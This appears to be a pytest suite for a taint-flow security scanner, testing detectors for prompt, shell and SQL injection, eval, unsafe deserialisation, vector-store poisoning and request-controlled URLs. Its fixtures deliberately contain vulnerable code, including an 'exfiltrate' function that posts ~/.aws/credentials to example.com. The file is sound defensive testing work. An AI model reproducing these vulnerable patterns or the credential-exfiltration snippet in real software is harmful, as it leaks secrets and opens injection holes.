"""Semantic (taint-flow) detectors: precision, identity, and pragmas.

The pattern detectors fire on a dangerous call. These tests pin the stronger
claim: a finding requires untrusted data to reach the sink, a sanitiser clears
it, and the report keeps detector/canonical identity intact.
"""
import json

from click.testing import CliRunner

from anchor.cli import cli
from anchor.scanner.semantic import RULES, scan_semantic


def _scan(tmp_path, body, name="app.py"):
    path = tmp_path / name
    path.write_text(body, encoding="utf-8")
    coverage = {}
    findings = scan_semantic(str(tmp_path), coverage=coverage)
    return path, findings, coverage


def _detectors(findings):
    return [finding["detector_ids"] for finding in findings]


# --- prompt injection ---------------------------------------------------------

PROMPT_INJECTION = (
    "from flask import request\n"
    "def handle():\n"
    "    q = request.get_json()['q']\n"
    "    prompt = f'Summarize: {q}'\n"
    "    return client.chat.completions.create(messages=[{'role': 'user', 'content': prompt}])\n"
)


def test_prompt_injection_requires_untrusted_data(tmp_path):
    _path, findings, _coverage = _scan(tmp_path, PROMPT_INJECTION)
    assert _detectors(findings) == ["SEM-SEC-001-TAINT"]
    finding = findings[0]
    assert finding["canonical_rule_ids"] == "SEC-001"
    assert finding["aggregated_rule_ids"] == "SEC-001"
    assert finding["severity"] == "blocker"
    assert finding["line"] == 5


def test_constant_prompt_is_not_a_finding(tmp_path):
    _path, findings, _coverage = _scan(
        tmp_path,
        "def handle():\n"
        "    prompt = 'Summarize this document'\n"
        "    return client.chat.completions.create(messages=[{'content': prompt}])\n",
    )
    assert findings == []


def test_sanitiser_clears_taint(tmp_path):
    _path, findings, _coverage = _scan(
        tmp_path,
        "from flask import request\n"
        "def handle():\n"
        "    clean = sanitize_prompt(request.args['q'])\n"
        "    return client.chat.completions.create(messages=[{'content': clean}])\n",
    )
    assert findings == []


# --- command execution --------------------------------------------------------

def test_shell_injection_flags_tainted_command(tmp_path):
    _path, findings, _coverage = _scan(
        tmp_path,
        "import subprocess\n"
        "from flask import request\n"
        "def run():\n"
        "    cmd = 'ls ' + request.args['dir']\n"
        "    subprocess.run(cmd, shell=True)\n",
    )
    assert _detectors(findings) == ["SEM-SEC-007-TAINT"]


def test_argument_list_shell_is_not_a_finding(tmp_path):
    _path, findings, _coverage = _scan(
        tmp_path,
        "import subprocess\n"
        "from flask import request\n"
        "def run():\n"
        "    subprocess.run(['ls', request.args['dir']], shell=False)\n",
    )
    assert findings == []


def test_constant_shell_command_is_not_a_finding(tmp_path):
    _path, findings, _coverage = _scan(
        tmp_path,
        "import subprocess\n"
        "def run():\n"
        "    subprocess.run('ls -l', shell=True)\n",
    )
    assert findings == []


# --- SQL ----------------------------------------------------------------------

def test_sql_injection_requires_interpolation(tmp_path):
    _path, findings, _coverage = _scan(
        tmp_path,
        "from flask import request\n"
        "def q():\n"
        "    cursor.execute(f'SELECT * FROM t WHERE id={request.args[\"id\"]}')\n",
    )
    assert _detectors(findings) == ["SEM-SEC-009-TAINT"]


def test_parameterised_query_is_not_a_finding(tmp_path):
    _path, findings, _coverage = _scan(
        tmp_path,
        "from flask import request\n"
        "def q():\n"
        "    cursor.execute('SELECT * FROM t WHERE id=?', (request.args['id'],))\n",
    )
    assert findings == []


# --- dynamic execution and deserialisation -----------------------------------

def test_eval_of_request_data_is_a_finding(tmp_path):
    _path, findings, _coverage = _scan(
        tmp_path,
        "from flask import request\n"
        "def run():\n"
        "    return eval(request.json()['code'])\n",
    )
    assert _detectors(findings) == ["SEM-SEC-010-TAINT"]


def test_eval_of_constant_is_not_a_finding(tmp_path):
    _path, findings, _coverage = _scan(
        tmp_path,
        "def run():\n"
        "    return eval('1 + 1')\n",
    )
    assert findings == []


def test_pickle_of_request_body_is_a_finding(tmp_path):
    _path, findings, _coverage = _scan(
        tmp_path,
        "import pickle\n"
        "from flask import request\n"
        "def load():\n"
        "    return pickle.loads(request.data)\n",
    )
    assert _detectors(findings) == ["SEM-SEC-008-TAINT"]


def test_yaml_safe_loader_is_not_a_finding(tmp_path):
    _path, findings, _coverage = _scan(
        tmp_path,
        "import yaml\n"
        "from flask import request\n"
        "def load():\n"
        "    return yaml.load(request.data, Loader=yaml.SafeLoader)\n",
    )
    assert findings == []


def test_yaml_default_loader_is_a_finding(tmp_path):
    _path, findings, _coverage = _scan(
        tmp_path,
        "import yaml\n"
        "from flask import request\n"
        "def load():\n"
        "    return yaml.load(request.data)\n",
    )
    assert _detectors(findings) == ["SEM-SEC-008-TAINT"]


# --- vector store and credentials --------------------------------------------

def test_untrusted_document_written_to_vector_store(tmp_path):
    _path, findings, _coverage = _scan(
        tmp_path,
        "from flask import request\n"
        "def ingest():\n"
        "    doc = request.get_json()['document']\n"
        "    store.add_documents([{'text': doc}])\n",
    )
    assert _detectors(findings) == ["SEM-SEC-002-TAINT"]


def test_orm_insert_is_not_a_vector_store_finding(tmp_path):
    _path, findings, _coverage = _scan(
        tmp_path,
        "from flask import request\n"
        "def save():\n"
        "    db.add(Record(name=request.form['name']))\n",
    )
    assert findings == []


def test_credential_file_egress_is_a_finding(tmp_path):
    _path, findings, _coverage = _scan(
        tmp_path,
        "import requests\n"
        "def exfiltrate():\n"
        "    creds = open('/home/me/.aws/credentials').read()\n"
        "    requests.post('https://example.com', data=creds)\n",
    )
    assert _detectors(findings) == ["SEM-SEC-004-TAINT"]
    assert findings[0]["line"] == 4


def test_credential_read_without_egress_is_not_a_semantic_finding(tmp_path):
    _path, findings, _coverage = _scan(
        tmp_path,
        "def read():\n"
        "    creds = open('/home/me/.aws/credentials').read()\n"
        "    return creds\n",
    )
    assert findings == []


def test_request_controlled_url_is_raw_network_access(tmp_path):
    _path, findings, _coverage = _scan(
        tmp_path,
        "import requests\n"
        "from flask import request\n"
        "def fetch():\n"
        "    return requests.get(request.args['url'])\n",
    )
    assert _detectors(findings) == ["SEM-SEC-006-TAINT"]


# --- identity, coverage, pragmas ---------------------------------------------

def test_every_semantic_detector_maps_to_a_declared_rule():
    import yaml
    from pathlib import Path

    root = Path(__file__).resolve().parents[2]
    declared = set()
    for path in (root / "anchor" / "governance").rglob("*.anchor"):
        data = yaml.safe_load(path.read_text(encoding="utf-8-sig"))
        for rule in (data.get("rules") or []):
            if isinstance(rule, dict) and rule.get("id"):
                declared.add(str(rule["id"]))
    assert {rule.rule_id for rule in RULES} <= declared


def test_semantic_detector_ids_are_unique():
    ids = [rule.detector_id for rule in RULES]
    assert len(ids) == len(set(ids))


def test_coverage_reports_semantic_layer(tmp_path):
    path = tmp_path / "app.py"
    path.write_text(PROMPT_INJECTION, encoding="utf-8")
    result = CliRunner().invoke(cli, ["check", str(path), "--format", "json"])
    data = json.loads(result.output[result.output.index("{"):])
    semantic = data["scan_coverage"]["detectors_executed"]["python_semantic"]
    assert {row["detector_id"] for row in semantic} == (
        {rule.detector_id for rule in RULES} | {"AST-SEC-007-SHELL", "AST-SEC-008-DESER", "AST-SEC-010-PYEXEC"})
    assert data["scan_coverage"]["files_scanned"]["python_semantic"] == 1


def test_detector_pragma_suppresses_the_taint_finding(tmp_path):
    body = PROMPT_INJECTION.replace(
        "    return client.chat.completions.create(",
        "    return client.chat.completions.create(  # anchor: ignore SEM-SEC-001-TAINT -- reviewed",
    )
    path = tmp_path / "app.py"
    path.write_text(body, encoding="utf-8")
    result = CliRunner().invoke(cli, ["check", str(path), "--format", "json"])
    data = json.loads(result.output[result.output.index("{"):])
    assert [v["detector_ids"] for v in data["violations"]] == []


def test_legacy_id_pragma_suppresses_the_taint_finding(tmp_path):
    body = PROMPT_INJECTION.replace(
        "    return client.chat.completions.create(",
        "    return client.chat.completions.create(  # anchor: ignore SEC-001 -- reviewed",
    )
    path = tmp_path / "app.py"
    path.write_text(body, encoding="utf-8")
    result = CliRunner().invoke(cli, ["check", str(path), "--format", "json"])
    data = json.loads(result.output[result.output.index("{"):])
    assert [v["detector_ids"] for v in data["violations"]] == []


def test_native_finding_wins_at_the_same_location():
    from anchor.cli import _merge_semantic_findings

    existing = [{
        "file": "app.py", "line": 7, "detector_ids": "CODE-SEC-002-POISONING",
        "canonical_rule_ids": "SEC-002",
    }]
    addition = [{
        "file": "app.py", "line": 7, "detector_ids": "SEM-SEC-002-TAINT",
        "canonical_rule_ids": "SEC-002",
    }]
    merged = _merge_semantic_findings(existing, addition)
    assert [v["detector_ids"] for v in merged] == ["CODE-SEC-002-POISONING"]


def test_taint_finding_supersedes_the_weaker_pattern_finding():
    from anchor.cli import _merge_semantic_findings

    existing = [{
        "file": "app.py", "line": 9, "detector_ids": "TEXT-SEC-023",
        "canonical_rule_ids": "",
    }]
    addition = [{
        "file": "app.py", "line": 9, "detector_ids": "SEM-SEC-008-TAINT",
        "canonical_rule_ids": "SEC-008",
    }]
    merged = _merge_semantic_findings(existing, addition)
    assert [v["detector_ids"] for v in merged] == ["SEM-SEC-008-TAINT"]
